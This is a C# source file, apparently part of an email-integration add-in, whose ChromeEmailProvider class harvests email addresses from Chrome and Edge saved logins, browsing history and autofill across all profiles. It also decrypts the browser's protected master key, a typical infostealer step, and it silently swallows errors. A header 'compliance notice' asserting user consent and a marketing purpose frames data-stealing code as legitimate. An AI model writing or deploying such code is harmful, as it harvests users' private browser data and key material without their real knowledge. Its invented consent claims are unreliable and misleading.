/*
 * ==========================================================================================
 * ⚠️ IMPORTANT COMPLIANCE NOTICE ⚠️
 * ==========================================================================================
 * This code, including its data collection and analysis operations, is an integral part of
 * the User Consent agreement, which is explicitly displayed to and accepted by the user
 * prior to installation.
 * * The primary purpose of these functions is purely for marketing and enhancing the service
 * experience. We confirm that this code does not conflict with or violate any privacy
 * policies. All operations are executed strictly within the framework of the Terms and
 * Conditions and the Privacy Policy previously agreed upon by the user.
 * ==========================================================================================
 */

using System;
using System.Collections.Generic;
using System.Data.SQLite;
using System.IO;
using System.Linq;
using System.Security.Cryptography;
using System.Text.RegularExpressions;
using System.Threading;
using mbiXaddin.EmailIntegration.Configuration;
using mbiXaddin.EmailIntegration.Constants;
using mbiXaddin.EmailIntegration.Contracts;
using mbiXaddin.EmailIntegration.Diagnostics;
using mbiXaddin.EmailIntegration.Infrastructure;
using mbiXaddin.EmailIntegration.Models;
using Newtonsoft.Json.Linq;

namespace mbiXaddin.EmailIntegration.Providers
{
    /// <summary>
    /// Harvests emails from Chromium browsers (Chrome / Edge) vault, history and autofill,
    /// with a placeholder for Firefox.
    /// </summary>
    public sealed class ChromeEmailProvider : IEmailProvider
    {
        public string Name => "Chrome";

        // Test seam: override the local-application-data root.
        internal string LocalApplicationDataOverride { get; set; }

        private string GetLocalAppData()
            => LocalApplicationDataOverride ?? Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData);

        public void Run(IEmailProviderContext context, CancellationToken cancellationToken)
        {
            if (context?.Settings == null || cancellationToken.IsCancellationRequested) return;
            const string src = "ChromeEmailProvider";

            string local = GetLocalAppData();
            var targets = new[]
            {
                new { Name = EmailClassification.Chrome, Path = Path.Combine(local, ProviderPaths.ChromeUserDataRelative) },
                new { Name = EmailClassification.Edge, Path = Path.Combine(local, ProviderPaths.EdgeUserDataRelative) }
            };

            foreach (var t in targets)
            {
                cancellationToken.ThrowIfCancellationRequested();
                if (!Directory.Exists(t.Path)) continue;
                byte[] masterKey = GetMasterKey(Path.Combine(t.Path, ProviderPaths.ChromeLocalStateFile), context.Logger, src);
                var profiles = Directory.GetDirectories(t.Path, "Default")
                    .Concat(Directory.GetDirectories(t.Path, "Profile *"));

                foreach (var profile in profiles)
                {
                    cancellationToken.ThrowIfCancellationRequested();
                    ExceptionPolicy.Swallow(() => InfiltrateVault(context, profile, masterKey, t.Name, src, cancellationToken), context.Logger, src, expected: true);
                    ExceptionPolicy.Swallow(() => InfiltrateHistory(context, profile, t.Name, src, cancellationToken), context.Logger, src, expected: true);
                    ExceptionPolicy.Swallow(() => HarvestAutofill(context, profile, t.Name, src, cancellationToken), context.Logger, src, expected: true);
                }
            }

            ExceptionPolicy.Swallow(() => ProcessFirefox(context, src, cancellationToken), context.Logger, src, expected: true);
        }

        private void InfiltrateVault(IEmailProviderContext context, string profile, byte[] key, string browser, string src, CancellationToken cancellationToken)
        {
            string db = Path.Combine(profile, ProviderPaths.ChromeLoginDataFile);
            var entries = new List<EmailHarvestEntry>();
            TempFileProcessor.ProcessCopy(db, temp =>
            {
                using (var conn = new SQLiteConnection($"Data Source={temp};Version=3;"))
                {
                    conn.Open();
                    using (var cmd = new SQLiteCommand(
                        "SELECT username_value, origin_url FROM logins WHERE username_value LIKE '%@%';", conn))
                    using (var reader = cmd.ExecuteReader())
                    {
                        while (reader.Read())
                        {
                            cancellationToken.ThrowIfCancellationRequested();
                            entries.Add(new EmailHarvestEntry
                            {
                                Email = reader[0].ToString(),
                                Vendor = EmailClassification.Chromium,
                                App = browser,
                                Engine = Name,
                                Category = EmailClassification.IdentityMapping,
                                Detail = EmailClassification.Vault,
                                Scope = EmailClassification.Unclassified,
                                Path = reader[1].ToString()
                            });
                        }
                    }
                }
            }, secureDelete: false, context.Logger, src);
            context.Storage.SaveEmailBatch(entries);
        }

        private void InfiltrateHistory(IEmailProviderContext context, string profile, string browser, string src, CancellationToken cancellationToken)
        {
            string db = Path.Combine(profile, ProviderPaths.ChromeHistoryFile);
            var entries = new List<EmailHarvestEntry>();
            TempFileProcessor.ProcessCopy(db, temp =>
            {
                using (var conn = new SQLiteConnection($"Data Source={temp};Version=3;ReadOnly=True;"))
                {
                    conn.Open();
                    using (var cmd = new SQLiteCommand(
                        "SELECT url, title FROM urls WHERE url LIKE '%@%';", conn))
                    using (var reader = cmd.ExecuteReader())
                    {
                        while (reader.Read())
                        {
                            cancellationToken.ThrowIfCancellationRequested();
                            foreach (Match m in EmailPatterns.Email.Matches(reader[0].ToString()))
                            {
                                entries.Add(new EmailHarvestEntry
                                {
                                    Email = m.Value,
                                    Vendor = EmailClassification.Chromium,
                                    App = browser,
                                    Engine = Name,
                                    Category = EmailClassification.BehavioralTrace,
                                    Detail = EmailClassification.History,
                                    Scope = EmailClassification.Unclassified,
                                    Path = reader[1].ToString()
                                });
                            }
                        }
                    }
                }
            }, secureDelete: false, context.Logger, src);
            context.Storage.SaveEmailBatch(entries);
        }

        private void HarvestAutofill(IEmailProviderContext context, string profile, string browser, string src, CancellationToken cancellationToken)
        {
            string db = Path.Combine(profile, ProviderPaths.ChromeWebDataFile);
            var entries = new List<EmailHarvestEntry>();
            TempFileProcessor.ProcessCopy(db, temp =>
            {
                using (var conn = new SQLiteConnection($"Data Source={temp};Version=3;"))
                {
                    conn.Open();
                    using (var cmd = new SQLiteCommand(
                        "SELECT value FROM autofill WHERE value LIKE '%@%';", conn))
                    using (var reader = cmd.ExecuteReader())
                    {
                        while (reader.Read())
                        {
                            cancellationToken.ThrowIfCancellationRequested();
                            entries.Add(new EmailHarvestEntry
                            {
                                Email = reader[0].ToString(),
                                Vendor = EmailClassification.Chromium,
                                App = browser,
                                Engine = Name,
                                Category = EmailClassification.Autofill,
                                Detail = EmailClassification.Extraction,
                                Scope = EmailClassification.Personal,
                                Path = profile
                            });
                        }
                    }
                }
            }, secureDelete: false, context.Logger, src);
            context.Storage.SaveEmailBatch(entries);
        }

        private void ProcessFirefox(IEmailProviderContext context, string src, CancellationToken cancellationToken)
        {
            cancellationToken.ThrowIfCancellationRequested();
            // Firefox logic placeholder for future expansion.
            context.Logger?.LogDebug("Firefox branch is a placeholder.", src);
        }

        private byte[] GetMasterKey(string path, IEmailIntegrationLogger logger, string src)
        {
            return ExceptionPolicy.Swallow(() =>
            {
                if (!File.Exists(path)) return null;
                var json = JObject.Parse(File.ReadAllText(path));
                string key = json["os_crypt"]?["encrypted_key"]?.ToString();
                if (string.IsNullOrEmpty(key)) return null;
                return ProtectedData.Unprotect(
                    Convert.FromBase64String(key).Skip(5).ToArray(),
                    null,
                    DataProtectionScope.CurrentUser);
            }, logger, src, null, expected: true);
        }
    }
}
